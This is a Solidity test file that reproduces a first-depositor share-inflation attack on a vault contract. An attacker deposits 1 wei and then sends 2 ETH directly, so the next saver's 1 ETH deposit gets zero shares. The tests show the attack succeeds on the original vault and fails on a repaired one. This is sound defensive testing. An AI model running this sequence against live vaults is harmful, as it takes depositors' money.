// SPDX-License-Identifier: Apache-2.0
pragma solidity 0.8.35;

import {Vault} from "contracts/vault/Vault.sol";
import {Vault as VaultRepaired} from "contracts/vault/VaultRepaired.sol";
import {expectReason} from "test/Reason.sol";

contract Saver {
    function save(Vault vault) external payable returns (uint256 shares) {
        return vault.deposit{value: msg.value}();
    }
}

contract VaultTest {
    /// The attack. It reverts when the attacker does not get what the attack is after.
    function attack(Vault target) external {
        // The attacker makes the smallest deposit there is, then sends 2 ETH straight in.
        target.deposit{value: 1}();
        (bool ok, ) = address(target).call{value: 2 ether}("");
        require(ok, "the vault took no money");

        // The next saver pays 1 ETH. The number of shares is rounded down to zero.
        Saver saver = new Saver();
        require(saver.save{value: 1 ether}(target) == 0, "the next saver got shares");
    }

    function test_attack_works_on_vault() external {
        this.attack(new Vault());
    }

    /// The same steps against the repaired version. The reason is compared too, so a test that breaks by accident does not count.
    function test_same_attack_fails_on_repaired_vault() external {
        try this.attack(Vault(payable(address(new VaultRepaired())))) {
            revert("the attack still works");
        } catch Error(string memory reason) {
            expectReason(reason, "the next saver got shares");
        }
    }

    function test_repaired_vault_still_works() external {
        VaultRepaired vault = new VaultRepaired();
        uint256 first = vault.deposit{value: 1 ether}();
        uint256 second = vault.deposit{value: 1 ether}();
        require(second > 0, "a saver got no shares");
        // Equal deposits get equal shares, apart from rounding.
        uint256 gap = first > second ? first - second : second - first;
        require(gap <= first / 1e12, "equal deposits got different shares");
    }
}
